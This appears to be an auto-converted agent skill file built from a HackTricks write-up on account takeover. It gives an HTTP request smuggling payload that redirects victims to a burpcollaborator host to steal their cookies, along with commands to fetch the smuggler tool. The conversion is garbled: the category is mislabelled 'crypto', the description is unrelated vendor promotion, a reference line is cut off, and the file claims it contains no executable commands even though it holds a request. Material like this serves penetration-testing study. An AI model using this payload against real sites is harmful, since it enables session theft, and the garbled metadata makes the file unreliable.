---
id: challenge-registration-takeover-vulnerabilities-ddfa63
name: Registration & Takeover Vulnerabilities
description: WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}
category: crypto
triggers: [registration takeover vulnerabilities, general, unknown, registration, takeover, vulnerabilities]
tools: [burpsuite, python, git]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-f7494e39c3e2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Registration & Takeover Vulnerabilities

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-f7494e39c3e2.json` (`TECH-228D763E53AC7144`)
**Source validation:** `imported`

## When to use

- Registration & Takeover Vulnerabilities
- general
- Unknown

## Steps

### 1. Account Takeover Via HTTP Request Smuggling

1\. Use smuggler to detect the type of HTTP Request Smuggling (CL, TE, CL.TE)\ powershell git clone https://github.com/defparam/smuggler.git cd smuggler python3 smuggler.py -h\ 2\. Craft a request which will overwrite the POST / HTTP/1.1 with the following data:\ GET http://something.burpcollaborator.net HTTP/1.1 X: with the goal of open redirect the victims to burpcollab and steal their cookies\ 3\. Final request could look like the following Hackerone reports exploiting this bug\ \* https://ha Documented artifact: GET / HTTP/1.1 Transfer-Encoding: chunked Host: something.com User-Agent: Smuggler/v1.0 Content-Length: 83 0 GET http://something.burpcollaborator.net HTTP/1.1 X: X

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
